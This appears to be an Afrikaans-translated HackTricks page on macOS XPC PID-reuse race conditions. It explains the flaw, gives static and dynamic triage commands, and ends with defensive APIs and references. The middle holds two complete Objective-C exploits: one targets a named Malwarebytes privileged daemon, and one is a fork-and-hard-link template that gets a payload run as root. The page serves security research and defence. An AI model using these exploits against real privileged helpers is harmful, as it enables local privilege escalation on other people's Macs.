# <span class="translation-source-anchor" id="macos-pid-reuse"></span>macOS-PID-hergebruik

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>PID-hergebruik

Wanneer ’n macOS-**XPC-diens** ’n oproeper staaf deur sy **PID** op te soek in plaas daarvan om geloofsbriewe te gebruik wat aan die ontvangde boodskap gekoppel is, kan dit kwesbaar wees vir ’n PID-hergebruikaanval. Die praktiese metode is nie om te wag totdat die PID-naamruimte omvou nie: die aanvaller stuur ’n XPC-versoek en roep onmiddellik **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** aan met `POSIX_SPAWN_SETEXEC`, waardeur die aanvaller se prosesbeeld vervang word met ’n **toegelate binêre lêer terwyl die PID behoue bly**.<sup>[[1]](#references)[[2]](#references)</sup>

As die bediener die versoek uit die tou haal en eers daarna daardie numeriese PID na ’n lewende proses herlei vir kode-ondertekening-, toestemmings-, pad- of ouerproseskontroles, sien dit die vervangende binêre lêer in plaas van die proses wat die boodskap gestuur het. `POSIX_SPAWN_START_SUSPENDED` hou die vertroude vervanger lewend en stabiel terwyl die bediener die kontrole uitvoer.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>Wat werklik meeding

Die kwesbare volgorde is ’n **TOCTOU-probleem met boodskapidentiteit**, nie bloot “PID’s kan herhaal word” nie:<sup>[[1]](#references)[[2]](#references)</sup>

1. ’n Aanvallerproses vestig of hervat ’n XPC-verbinding en plaas die bevoorregte versoek in die tou.
2. Voordat die diens die verbinding se PID na ’n `SecCodeRef` of ’n ander prosesobjek omskakel, vervang die aanvaller dieselfde prosesbeeld met ’n goedgekeurde uitvoerbare lêer deur `POSIX_SPAWN_SETEXEC` te gebruik.
3. Die diens bekragtig die goedgekeurde beeld wat tans aan daardie PID gekoppel is, en voer dan die reeds in die tou geplaasde, deur die aanvaller beheerde versoek uit.

Enige PID-brug in ’n magtigingsdatavloei is verdag: `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` of `audit_token_to_pid` gevolg deur `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` of ’n pasgemaakte handtekeningverifieerder. ’n PID wat slegs vir aantekening gebruik word, is nie genoeg nie; bevestig dat dit die toelatings-/weieringsbesluit beïnvloed. Ondersoek ook foutpaaie: om eers ’n ouditbewysspoektoken-opsoek te probeer, maar **na die PID terug te val wanneer dit misluk** , stel dieselfde wedloop weer in werking. Hierdie terugvalpatroon het voorgekom in ’n ontleding van Intego se bevoorregte XPC-dienste in 2026.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Vinnige statiese en dinamiese triage

Begin by die verbindingshanteerder en volg elke PID-produserende oproep na kode-ondertekening-, toestemmings-, uitvoerbare-pad- of weergawekontroles. Hierdie opdragte bied ’n vinnige eerste ondersoek van ’n kandidaat-hulpprogram; selfs afgeskaalde binêre lêers openbaar dikwels steeds ingevoerde simbole, Objective-C-keurders of diagnostiese stringe:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Plaas tydens ’n beheerde toets ’n breekpunt op of haak beide die PID-bron en sy verifieerder. ’n Treffer op `xpc_connection_get_pid` of `-processIdentifier` is slegs ’n leidraad; die nuttige bewys is ’n latere opsoek van dieselfde **heelgetal** nadat die versoek ontvang is. Frida kan ook die toepassingspesifieke verifieerder en bevoorregte keurder haak om vas te stel of die keurder uitgevoer word wanneer die PID-wedloop gewen word.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>Uitbuitingsvoorbeeld

As jy die funksie **`shouldAcceptNewConnection`** vind, of ’n funksie wat daardeur aangeroep word wat **aanroep** **`processIdentifier`** en nie **`auditToken`** aanroep nie. Dit beteken waarskynlik dat dit die **proses se PID verifieer** en nie die ouditteken nie.\
Soos byvoorbeeld in hierdie beeld (geneem uit die verwysing):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

Kyk na hierdie voorbeelduitbuiting (ook uit die verwysing geneem) om die twee dele van die uitbuiting te sien:<sup>[[1]](#references)</sup>

- Een wat **verskeie forks genereer**
- **Elke fork** sal die **lading** na die XPC-diens **stuur** terwyl dit **`posix_spawn`** uitvoer net nadat die boodskap gestuur is.

> [!CAUTION]
> Wanneer daar met `fork()` vanuit ’n Objective-C-proses meegeding word, begin die uitbuiting met `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` uitgevoer, of sluit die merker `__objc_fork_ok` in:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
Eerste opsie: gebruik **`NSTasks`** en ’n argument om die kinderprosesse te begin om die RC uit te buit

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
Hierdie voorbeeld gebruik ’n rou **`fork`** om **kinderprosesse te begin wat die PID-wedlooptoestand sal uitbuit** , en buit dan **’n ander wedlooptoestand via ’n harde skakel uit:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Maak die wedloop reproduseerbaar

Die volgende instelpunte kom herhaaldelik voor in werkende PID-hergebruik-uitbuitings en onlangse toetse van bevoorregte helpers:<sup>[[1]](#references)[[3]](#references)</sup>

- Stuur die versoek en roep `posix_spawn` onmiddellik aan; **moenie** vir die antwoord wag nie. Die versoek moet reeds in die tou wees wanneer die bediener die PID opsoek ná die beeldvervanging.
- Hou `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED` saam. Die eerste vlag behou die PID van die proses wat aan die wedloop deelneem; die tweede keer dat die geldige teiken afsluit of van toestand verander voordat validering plaasvind.
- Gebruik verskeie kortlewende deelnemers aan die wedloop en herhaal die volledige verbinding-/versoek-/exec-volgorde. Die optimale aantal hang van die teiken af; te veel kinderprosesse kan die diens vertraag en die tydvenster vererger.
- Die vervanging moet aan die bediener se **volledige** vereiste voldoen. Hergebruik waar moontlik die wettige kliëntbinêre lêer en kontroleer eers die aangewese vereiste daarvan met `codesign -d -r- "/path/to/client.app"`.
- Roep eers ’n onskadelike uitgevoerde selector of ’n leesalleen-metode aan. Dit skei die suksesvolle verifikasie van die suksesvolle uitbuiting van ’n latere bevoorregte primitief.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>Vermy die PID-brug

Op macOS 13+ stel Foundation `-[NSXPCConnection setCodeSigningRequirement:]` beskikbaar. Stel die eweknie se vereiste presies een keer en **voor** `resume`; misvormde vereistestringe veroorsaak ’n uitsondering (of ’n Swift-fatale fout), en ’n boodskap van ’n eweknie wat nie aan die vereiste voldoen nie, maak die verbinding ongeldig. Dit stel XPC in staat om die eweknie se kode-identiteit af te dwing sonder dat toepassingskode ’n PID hoef op te soek.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

Vir die moderne laevlak-luisteraar-API op macOS 26+ pas `xpc_listener_set_peer_requirement` ’n gevalideerde `xpc_peer_requirement_t` toe terwyl die luisteraar onaktief is. XPC laat versoeke wat nie daaraan voldoen nie, val; ewekniesessies wat vanaf die luisteraar geskep word, **erf dit nie** ; pas dus ook ’n geskikte sessievereiste toe wanneer daardie sessies bevoorregte bewerkings magtig.<sup>[[7]](#references)</sup>

> [!WARNING]
> Moenie dit probeer “regstel” deur ’n ouditteken te kopieer en dit dan terug na ’n PID om te skakel vir die werklike `SecCode`-opsoek nie. Behou die identiteit wat van die ouditbewys afgelei is deur die magtigingsbesluit heen, of gebruik ’n XPC-eis-API vir eweknieë deurgaans.<sup>[[2]](#references)[[6]](#references)</sup> Die verbindingswye ouditbewys-API’s het ook ’n afsonderlike rasklas, bespreek in [macOS-aanval op xpc_connection_get_audit_token](macos-xpc_connection_get_audit_token-attack.md).

## <span class="translation-source-anchor" id="other-examples"></span>Ander voorbeelde

- [**Intego X9: Waarom jou macOS-antivirus nie PID’s moet vertrou nie**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - LPE teen ’n antivirus se bevoorregte helper wat kliënte volgens PID geverifieer het.<sup>[[3]](#references)</sup>
- [**Benut GOG Galaxy se XPC-diens vir voorregte-eskalasie in macOS**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe hergebore (Deel II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Leer XPC-uitbuiting – Deel 2: Sê nee vir die PID!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [Moenie die PID vertrou nie!: verhale van ’n eenvoudige logikafout en waar om dit te vind – Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: Waarom jou macOS-antivirus nie PID’s moet vertrou nie](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [Benut GOG Galaxy se XPC-diens vir voorregte-eskalasie in macOS](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe hergebore (Deel II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple-ontwikkelaar — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple-ontwikkelaar — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
